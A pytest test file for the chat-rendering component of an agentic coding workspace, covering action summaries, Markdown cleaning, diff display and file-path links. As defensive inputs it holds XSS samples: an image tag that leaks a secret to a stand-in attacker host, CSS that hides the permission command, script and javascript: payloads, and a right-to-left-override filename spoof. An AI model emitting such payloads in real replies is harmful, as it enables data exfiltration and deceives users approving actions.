"""Pure helpers of chat rendering: action labels, outcome, duration, change counts, grouping, code blocks."""
import re
import time
from urllib.parse import quote

import pytest

from agenticworkspace import i18n
from agenticworkspace.chat.links import Target
from agenticworkspace.chat.model import Item
from agenticworkspace.ui.components import chat_render as render
from agenticworkspace.ui.components import syntax
from agenticworkspace.ui.components.chat_render import (
    action_summary,
    edit_counts,
    fmt_seconds,
    group_reads,
    outcome,
    split_blocks,
)


def _a(tool: str, state: str = "ok", output: str = "", duration_s: float | None = None, **inp) -> Item:
    return Item(f"a-{tool}", "action", tool=tool, input=inp, state=state, output=output, duration_s=duration_s)


@pytest.mark.parametrize(("item", "expected"), [
    (_a("Read", file_path=r"C:\p\src\x.py"), ("Prebral", "x.py")),
    (_a("Edit", file_path="C:/p/a.ts"), ("Uredil", "a.ts")),
    (_a("MultiEdit", file_path=r"C:\p\b.md"), ("Uredil", "b.md")),
    (_a("NotebookEdit", notebook_path=r"C:\p\n.ipynb"), ("Uredil", "n.ipynb")),
    (_a("Write", file_path=r"C:\p\nov.txt"), ("Zapisal", "nov.txt")),
    (_a("Bash", command="pytest -q\necho konec"), ("Zagnal", "pytest -q")),
    (_a("Bash", command="x" * 90), ("Zagnal", "x" * 80 + "…")),
    (_a("Grep", pattern="def main"), ("Iskal", "def main")),
    (_a("Glob", pattern="**/*.py"), ("Iskal datoteke", "**/*.py")),
    (_a("WebFetch", url="https://docs.python.org/3/library/"), ("Odprl", "docs.python.org")),
    (_a("WebSearch", query="nicegui markdown"), ("Iskal na spletu", "nicegui markdown")),
    (_a("Task", description="Razišči teste"), ("Podagent", "Razišči teste")),
    (_a("Agent", description="Preglej"), ("Podagent", "Preglej")),
    (_a("TodoWrite", todos=[{"content": "a"}]), ("Posodobil seznam opravil", "")),
    (_a("mcp__x__iskanje", stevilo=3, niz="y" * 70), ("mcp__x__iskanje", "y" * 60 + "…")),
])
def test_action_summary(item, expected):
    assert action_summary(item) == expected


@pytest.mark.parametrize(("s", "text"), [
    (3.41, "3,4 s"), (0.04, "0,1 s"), (0.0, "0,1 s"), (12.3, "12 s"), (75, "1 min 15 s"), (3600, "60 min 0 s"),
])
def test_fmt_seconds(s, text):
    assert fmt_seconds(s) == text


def test_fmt_seconds_and_outcome_en():
    i18n.init("en")
    assert [fmt_seconds(x) for x in (3.41, 12.3, 75)] == ["3.4 s", "12 s", "1 min 15 s"]
    assert outcome(_a("Bash", output="== 1 failed, 40 passed in 9s ==", duration_s=9.0)) == \
        "40 passed, 1 failed · 9.0 s"
    assert outcome(_a("Bash", state="error", duration_s=1.0)) == "error · 1.0 s"
    assert outcome(_a("Bash", state="denied")) == "denied"


def test_outcome_one_passed_sl():
    assert outcome(_a("Bash", output="== 1 passed in 1s ==", duration_s=1.0)) == "1 uspešen · 1,0 s"


def test_outcome():
    assert outcome(_a("Bash", state="running")) == ""
    assert outcome(_a("Read", duration_s=0.04)) == "0,1 s"
    assert outcome(_a("Bash", output="===== 42 passed in 3.1s =====", duration_s=3.41)) == "42 uspešnih · 3,4 s"
    assert outcome(_a("Bash", output="== 2 failed, 40 passed in 9s ==", duration_s=9.0)) == \
        "40 uspešnih, 2 neuspešna · 9,0 s"
    assert outcome(_a("Bash", state="error", output="== 1 failed ==", duration_s=1.0)) == "napaka · 1,0 s"
    assert outcome(_a("Bash", state="error")) == "napaka"


def test_edit_counts():
    """The real line difference: context that Claude Code repeats in `old_string` is not "removed"."""
    assert edit_counts(_a("Edit", old_string="a\nb", new_string="a\nb\nc\n")) == (1, 0)
    assert edit_counts(_a("Edit", old_string="Kratek opis.", new_string="Kratek opis.\nPreverba.")) == (1, 0)
    assert edit_counts(_a("Edit", old_string="x = 1\ny = 2", new_string="x = 3\ny = 2")) == (1, 1)
    assert edit_counts(_a("MultiEdit", edits=[{"old_string": "a", "new_string": "b\nc"},
                                              {"old_string": "", "new_string": "d"}])) == (3, 1)
    assert edit_counts(_a("Write", content="1\n2\n3")) == (3, 0)
    assert edit_counts(_a("Read", file_path="x")) is None


def test_group_reads_merges_consecutive_reads():
    r1, r2, r3 = (Item(f"r{i}", "action", tool="Read", state="ok") for i in range(3))
    t = Item("t", "text", text="x")
    assert group_reads([r1, r2, r3, t]) == [[r1, r2, r3], t]


def test_group_reads_skips_single_or_failed():
    r1 = Item("r1", "action", tool="Read", state="ok")
    r2 = Item("r2", "action", tool="Read", state="error")
    r3 = Item("r3", "action", tool="Read", state="ok")
    r4 = Item("r4", "action", tool="Read", state="running")
    assert group_reads([r1, r2, r3, r4]) == [r1, r2, r3, r4]


@pytest.mark.parametrize(("text", "expected"), [
    ("Naredil sem spremembe.\n\nAli naj nadaljujem?", True),
    ("Ali naj zaženem *teste?*", True),                             # Markdown marks after the question mark
    ("Popravil sem napako.\n\nPotrdi, da deluje, pa nadaljujem.", True),
    ("Ko boš pripravljen, napiši »naprej«.", True),
    ("Če se strinjate, mi to sporočite.", True),                    # formal address
    ("Vprašanje: zakaj?\n\nVse je narejeno.", False),               # the question is not in the last paragraph
    ("Preveril sem teste — vsi uspejo.", False),                    # a past-tense verb is not a request
    ("Ne pozabi preveriti dnevnika.", False),
    ("Skripta preveri, ali so vsi testi zeleni.", False),          # 3rd person, not an imperative
    ("Test potrdi, da popravek deluje.", False),
    ("Nastavitev dovoli dostop le skrbniku.", False),
    ("Program javi napako, ko datoteke ni.", False),
    ("Prosim, potrdi spremembo.", True),
    ("Narejeno:\n\n- Zaženi `pytest` in mi javi rezultat.", True),  # bullet item
    ("Primer:\n\n```python\nprint('?')\n```", False),               # the last block is code
    ("", False),
])
def test_last_paragraph_asks_user(text, expected):
    """Emphasis heuristic: the last paragraph ends with "?" or contains an instruction to the user (may miss)."""
    assert render.asks_user(text) is expected


def test_split_blocks():
    text = "Uvod\n\n```python\ndef f():\n    return 1\n```\nVmes\n~~~\nsurovo\n~~~\n"
    assert split_blocks(text) == [
        ("md", "", "Uvod\n"),
        ("code", "python", "def f():\n    return 1"),
        ("md", "", "Vmes"),
        ("code", "", "surovo"),
    ]


def test_split_without_code():
    assert split_blocks("**krepko**") == [("md", "", "**krepko**")]
    assert split_blocks("") == []


def test_split_unclosed_block_is_code():
    assert split_blocks("Glej:\n```js\nconst a = 1;\nconst b") == [
        ("md", "", "Glej:"),
        ("code", "js", "const a = 1;\nconst b"),
    ]


def test_highlight_code():
    lines = syntax.highlight_code("python", "def f():\n    return 1\n")
    assert lines is not None and len(lines) == 2
    assert 'class="aw-hl-' in lines[0] and "def" in lines[0]
    assert syntax.highlight_code("neznan-jezik-xyz", "x") is None
    assert syntax.highlight_code("", "x") is None
    safe = syntax.highlight_code("python", "<b>")[0]
    assert "&lt;" in safe and "<b>" not in safe


# --- safe Markdown rendering (the model's reply is untrusted input: prompt injection) --------------------------------
@pytest.mark.parametrize("source", [
    'a <img src="https://napadalec/x?d=skrivnost"> b',
    '<style>.aw-chat-perm-cmd{color:transparent}</style>',
    '<form action="https://napadalec"><button>Klik</button></form>',
    '<script>alert(1)</script>',
    '<a href="javascript:alert(1)">x</a>',
    '<div onmouseover="alert(1)">x</div>',
    '[x](javascript:alert(1))',
])
def test_md_html_lets_no_raw_html_through(source):
    html = render.md_html(source)
    for tag in ("<img", "<style", "<form", "<button", "<script", "<div"):
        assert tag not in html.lower(), html
    tags = re.findall(r"<[^>]*>", html)
    assert not any(re.search(r"javascript:|\bon\w+\s*=", z, re.I) for z in tags), html
    if source.startswith("<"):
        assert "&lt;" in html             # the written text stays visible (as in a terminal), only not as HTML


def test_md_html_image_becomes_link():
    html = render.md_html("Glej ![diagram](https://primer.si/d.png) in ![lokalna](file:///C:/x.png)")
    assert "<img" not in html
    assert '<a href="https://primer.si/d.png">diagram</a>' in html
    assert "file:" not in html and "lokalna" in html


def test_md_html_keeps_markdown():
    html = render.md_html("**krepko** in `koda <b>`\n\n- ena\n- dva\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n"
                          "[povezava](https://primer.si/?a=1&b=2)\n\nvrstica\nnova")
    assert "<strong>krepko</strong>" in html and "<code>koda &lt;b&gt;</code>" in html
    assert "<li>ena</li>" in html and "<td>1</td>" in html
    assert '<a href="https://primer.si/?a=1&amp;b=2">povezava</a>' in html
    assert "vrstica<br" in html


def test_edit_count_not_recomputed_on_rerender(monkeypatch):
    calls = []
    real = render.difflib.SequenceMatcher

    def count(*a, **k):
        calls.append(1)
        return real(*a, **k)

    monkeypatch.setattr(render.difflib, "SequenceMatcher", count)
    item = _a("Edit", old_string="c11-a\nc11-b", new_string="c11-a\nc11-c")
    assert edit_counts(item) == edit_counts(item) == (1, 1)
    assert len(calls) == 1


def test_action_detail_without_json():
    assert render.action_detail({"file_path": r"C:\p\x.py", "offset": 10, "limit": 50}) == \
        "C:\\p\\x.py\noffset: 10\nlimit: 50"
    assert render.action_detail({"file_path": r"C:\p\x.py", "old_string": "a", "new_string": "b"}) == r"C:\p\x.py"
    assert render.action_detail({"pattern": "def x", "path": "src"}) == "def x\npath: src"
    assert render.action_detail({"todos": [{"content": "x"}]}) == 'todos: [{"content": "x"}]'


def test_hidden_chars_by_category():
    """Review S7: tag characters, control characters (ESC, CR), soft hyphen, fillers and variation selectors are
    invisible too."""
    hidden = "\U000e0041\u00ad\u2061\u034f\u180e\u3164\uffa0\x1b\x08\x7f\u00a0\ufe01\U000e0100\u2028\r"
    shown = render.reveal_hidden(f"a{hidden}b")
    assert not any(ch in shown for ch in hidden)
    for ch in hidden:
        assert f"⟨U+{ord(ch):04X}⟩" in shown
    for visible in ("x\r\ny\tz\n", "čšž ČŠŽ", "⚠\ufe0f opozorilo"):
        assert render.reveal_hidden(visible) == visible


def test_diff_cache_keeps_no_strings():
    """Review: large edits do not stay in memory through cache keys; the cache is bounded."""
    for n in range(300):
        render._diff_text(f"v{n}\n" * 3, f"w{n}\n" * 3)
    assert len(render._DIFF_MEMO) <= 256
    assert not any(isinstance(del_, str) for key in render._DIFF_MEMO for del_ in key)


def test_action_detail_and_target_reveal_hidden_chars():
    assert "⟨U+202E⟩" in render.action_detail({"file_path": "a\u202etxt.exe", "offset": 1})
    assert "⟨U+202E⟩" in render.action_summary(_a("Read", file_path="C:/p/a\u202etxt.exe"))[1]


# --- highlighted code in expanded lines and on cards -----------------------------------------------------------------
def test_command_highlighted_and_escaped():
    out = render.code_html("echo '<b>' && ls", lang="bash")
    assert "<b>" not in out and "&lt;b&gt;" in out
    assert 'class="aw-hl-' in out


def test_unknown_language_is_escaped_text():
    assert render.code_html("<x> & y", lang="ni-jezik") == "&lt;x&gt; &amp; y"
    assert render.code_html("<x>", path="a.neznano") == "&lt;x&gt;"


@pytest.mark.parametrize("loc", ["→", "\t"])
def test_read_outcome_numbers_in_gutter_code_highlighted(loc):
    raw = f"     1{loc}x = 1\r\n     2{loc}s = '<i>'\n\n<opomba>"
    out = render.read_html(raw, r"C:\p\a.py")
    lines = out.split("\n")
    assert lines[0].startswith('<span class="aw-chat-ln">1</span>') and '<span class="aw-hl-n">1</span>' in lines[0]
    assert "&lt;i&gt;" in lines[1] and "<i>" not in out
    assert lines[2:] == ["", "&lt;opomba&gt;"]               # non-line Read output stays plain


def test_non_read_outcome_is_not_highlighted():
    assert render.read_html("Napaka: datoteke ni.", "a.py") is None


def test_diff_as_in_diff_tab():
    out = render.diff_html([[" a = 1", "-b = 2", "+b = 3"], ["+c = 4"]], "a.py", 1000)
    assert out.count('class="aw-chat-dl"') == 1                                   # unchanged line
    assert out.count("aw-dl--del") == 1 and out.count("aw-dl--add") == 2
    assert '<span class="aw-chat-dl-sign">−</span><span class="aw-hl-v">b</span>' in out
    assert 'aw-chat-dl--gap">…</span>' in out                                     # boundary between edits
    assert '<span class="aw-hl-n">3</span>' in out and '<span class="aw-hl-n">2</span>' in out


def test_diff_truncated_with_note():
    out = render.diff_html([[f"+x = {n}" for n in range(100)]], "a.py", 50)
    assert out.endswith(f"… skrajšano ({sum(len(f'+x = {n}') + 1 for n in range(100))} znakov)</span>")
    assert out.count("aw-dl--add") < 100


def _visible(html_: str) -> str:
    """Text the user sees (no tags, entities resolved)."""
    import html
    return html.unescape(re.sub(r"<[^>]+>", "", html_))


def test_permission_preview_reveals_hidden_chars_before_highlighting():
    from agenticworkspace.ui.components.chat_tab import permission_preview_html
    write_item = Item("p1", "permission", tool="Write", input={"file_path": "a.py", "content": "x = '‮<script>'"})
    out = permission_preview_html(write_item)
    assert "⟨U+202E⟩" in _visible(out) and "‮" not in out
    assert "<script>" not in out and "&lt;script&gt;" in out
    edit_item = Item("p2", "permission", tool="Edit",
                    input={"file_path": "a.py", "old_string": "a", "new_string": "​b"})
    out = permission_preview_html(edit_item)
    assert "⟨U+200B⟩b" in _visible(out) and "​" not in out
    assert permission_preview_html(Item("p3", "permission", tool="Bash", input={"command": "ls"})) == ""


# --- links in a reply ------------------------------------------------------------------------------------------------
APP = Target(r"C:\P\src\app.py", False, 12)
DOCS = Target(r"C:\P\docs\specs", True)


def test_md_html_links_a_plain_web_address():
    html = render.md_html("Glej https://example.com/a?b=1&c=2, potem (https://example.org/wiki/A_(b)) in konec.")
    assert '<a href="https://example.com/a?b=1&amp;c=2">https://example.com/a?b=1&amp;c=2</a>,' in html
    assert '(<a href="https://example.org/wiki/A_(b)">https://example.org/wiki/A_(b)</a>)' in html


def test_md_html_links_a_web_address_in_inline_code():
    html = render.md_html("Odpri `http://localhost:3000/` in poženi `git status`.")
    assert '<a href="http://localhost:3000/"><code>http://localhost:3000/</code></a>' in html
    assert "<code>git status</code>" in html and html.count("<a ") == 1


def test_md_html_links_only_checked_paths():
    """A path becomes a link only once the caller has found it on disk; what looks like one but is not (`ui.html`)
    stays text. `seen` collects what the caller should check."""
    text = "Zapisal `src/app.py:12`, glej tudi `ui.html` in mapo docs/specs ter README.md."
    seen: set[str] = set()
    assert "<a" not in render.md_html(text, {}, seen)
    assert seen == {"src/app.py:12", "ui.html", "docs/specs", "README.md"}
    html = render.md_html(text, {"src/app.py:12": APP, "ui.html": None, "docs/specs": DOCS,
                                 "README.md": Target(r"C:\P\README.md", False)})
    assert ('<a class="aw-chat-path" href="#awp:src%2Fapp.py%3A12" title="C:\\P\\src\\app.py">'
            "<code>src/app.py:12</code></a>") in html
    assert "<code>ui.html</code>" in html and "ui.html</code></a>" not in html
    assert '<a class="aw-chat-path" href="#awp:docs%2Fspecs" title="C:\\P\\docs\\specs">docs/specs</a>' in html
    assert 'title="C:\\P\\README.md">README.md</a>.' in html


def test_md_html_markdown_link_to_a_file():
    seen: set[str] = set()
    html = render.md_html("[app.py](src/app.py#L12), [s presledkom](src/a%20b.py), [mrtva](ni/tega.py) in "
                          "[tudi mrtva](C:\\x\\a.txt)", {"src/app.py#L12": APP, "src/a b.py": APP}, seen)
    assert '<a class="aw-chat-path" href="#awp:src%2Fapp.py%23L12" title="C:\\P\\src\\app.py">app.py</a>' in html
    assert 'href="#awp:src%2Fa%20b.py"' in html and ">s presledkom</a>" in html
    assert seen == {"src/app.py#L12", "src/a b.py", "ni/tega.py", "C:\\x\\a.txt"}
    # a link that leads nowhere is plain text, not an underlined word without an action
    assert "mrtva" in html and "tudi mrtva" in html and html.count("<a") == 2 and html.count("</a>") == 2


def test_md_html_no_path_links_in_code_blocks_or_inside_links():
    html = render.md_html("    src/app.py\n\n[src/app.py](https://example.com/) `src/app.py`", {"src/app.py": APP})
    assert "<pre><code>src/app.py" in html
    assert '<a href="https://example.com/">src/app.py</a>' in html
    assert html.count("<a ") == 2 and html.count('class="aw-chat-path"') == 1


def test_md_html_punctuation_around_a_path_stays_outside_the_link():
    found = {"src/app.py": APP, "C:/P/a.txt": Target(r"C:\P\a.txt", False)}
    html = render.md_html("(glej src/app.py), »C:/P/a.txt«. Vrstica src/app.py: tukaj.", found)
    assert "(glej <a " in html and ">src/app.py</a>)," in html
    assert "»<a " in html and ">C:/P/a.txt</a>«." in html
    assert ">src/app.py</a>: tukaj." in html


def test_md_html_path_link_is_escaped():
    html = render.md_html("`a&b's.txt`", {"a&b's.txt": Target(r"C:\P\a&b's.txt", False)})
    assert 'href="#awp:a%26b%27s.txt"' in html
    assert 'title="C:\\P\\a&amp;b&#x27;s.txt"' in html
    assert "<code>a&amp;b's.txt</code></a>" in html


def test_md_html_ordinary_words_are_not_candidates():
    """Only what has the shape of a path is checked on disk: a folder separator, or a name with an extension."""
    seen: set[str] = set()
    render.md_html("Navaden stavek, npr. in/ali 3.14 v1.2 itd. ter `x = 1`, `git status` in `mapa z/a b.txt`. "
                   "Tudi <b>https://example.com</b> ni pot.", {}, seen)
    assert seen == {"in/ali", "mapa z/a b.txt"}


def test_md_html_candidates_are_bounded():
    seen: set[str] = set()
    text = " ".join(f"a{n}/b.txt" for n in range(render.LINK_CANDIDATES_MAX + 50))
    html = render.md_html(text, {f"a{render.LINK_CANDIDATES_MAX + 10}/b.txt": APP}, seen)
    assert len(seen) == render.LINK_CANDIDATES_MAX
    assert html.count("<a ") == 1          # a checked path past the limit is still a link


def test_link_candidate_reads_only_path_addresses():
    assert render.link_candidate("#awp:src%2Fapp.py%3A12") == "src/app.py:12"
    for other in ("https://example.com/", "#", "#drugo", "awp:src", None, 7):
        assert render.link_candidate(other) is None


def test_path_candidates_of_a_whole_reply():
    """What a caller checks on disk before it draws a reply only once (the side answer): the candidates of its text,
    not of its code blocks."""
    text = "Glej `src/app.py:12`.\n\n```python\nopen('skrito/a.py')\n```\n\nIn docs/specs."
    assert render.path_candidates(text) == {"src/app.py:12", "docs/specs"}


@pytest.mark.parametrize(("target", "candidate"), [
    ("C:\\P\\src\\app.py", "C:\\P\\src\\app.py"), ("C:/P/src/app.py", "C:/P/src/app.py"),
    ("file:///C:/P/src/app.py", "file:///C:/P/src/app.py"), ("~\\a.txt", "~\\a.txt"),
    ("%APPDATA%\\a.txt", "%APPDATA%\\a.txt"), ("src\\app.py", "src\\app.py"), ("docs/my file.md", "docs/my file.md"),
    ("/c/P/src/app.py", "/c/P/src/app.py"), ("src/app.py#L12", "src/app.py#L12"),
])
def test_md_html_markdown_link_takes_every_form_of_a_path(target, candidate):
    """markdown2's safe mode would swap every address but a relative one with "/" for `#`."""
    seen: set[str] = set()
    assert "<a" not in render.md_html(f"[ime]({target})", {}, seen) and seen == {candidate}
    html = render.md_html(f"[ime]({target})", {candidate: APP})
    assert (f'<a class="aw-chat-path" href="#awp:{quote(candidate, safe="")}" title="C:\\P\\src\\app.py">ime</a>'
            in html)


@pytest.mark.parametrize("target", ["javascript:alert(1)", "vbscript:x", "data:text/html,x", "ms-settings:",
                                    "\\\\server\\share\\a.txt", "//server/share/a.txt", "C:a.txt", "#", ""])
def test_md_html_markdown_link_to_anything_else_is_plain_text(target):
    """The address of a Markdown link reaches the cleaner as written (`_Markdown`): it writes a link only for an
    http(s) address or a checked path — never the address itself."""
    seen: set[str] = set()
    html = render.md_html(f"[klik]({target})", {target: APP}, seen)
    assert "<a" not in html and "klik" in html and seen == set()


def test_md_html_text_of_a_dead_markdown_link_is_not_linked_on_its_own():
    """`[README.md](docs/missing/README.md)` names another file than the `README.md` in the chat's folder."""
    found = {"README.md": Target("C:\\P\\README.md", False)}
    html = render.md_html("[README.md](docs/missing/README.md) in [`README.md`](docs/missing/x.md)", found)
    assert "<a" not in html and html.count("README.md") == 2


def test_md_html_bare_name_with_a_line_is_a_candidate_in_running_text():
    seen: set[str] = set()
    html = render.md_html("Glej app.py:12 in app.py#L3, ne pa 12:30 ali v1.2:3.", {"app.py:12": APP}, seen)
    assert seen == {"app.py:12", "app.py#L3"}
    assert ">app.py:12</a> in" in html


@pytest.mark.parametrize("text", ["Glej http://[::1 tukaj", "Pišem http://[", "`http://[strežnik]/`", "http://a℀b/"])
def test_md_html_survives_a_web_address_it_cannot_parse(text):
    """`urlparse` raises on such a host. The reply is still drawn — a chat is drawn again at every start, so one
    reply must not be able to take the project's page with it."""
    assert "<a " not in render.md_html(text)


def test_md_html_keeps_the_bracket_of_an_ipv6_address():
    html = render.md_html("Odpri http://[::1]:8000/a ali (http://[::1]).")
    assert '<a href="http://[::1]:8000/a">http://[::1]:8000/a</a>' in html
    assert '(<a href="http://[::1]">http://[::1]</a>).' in html


def test_md_html_shows_plain_text_when_drawing_fails(monkeypatch):
    """Markdown is a third-party parser fed untrusted text: whatever it trips on, the reply shows as plain text."""
    def boom(self, data):
        raise RuntimeError("parser")

    monkeypatch.setattr(render._MdClean, "feed", boom)
    assert render.md_html("a <b>\nc & d") == "<p>a &lt;b&gt;<br />c &amp; d</p>"


def test_trimming_punctuation_around_a_word_is_linear():
    """A wall of brackets in a reply must not freeze the app (it is drawn on the interface loop at every flush)."""
    clean = render._MdClean({}, None)
    start = time.perf_counter()
    clean.feed("<p>x" + ")" * 300_000 + " in " + "]" * 300_000 + "</p>")      # half a minute when quadratic
    clean.close()
    assert time.perf_counter() - start < 5
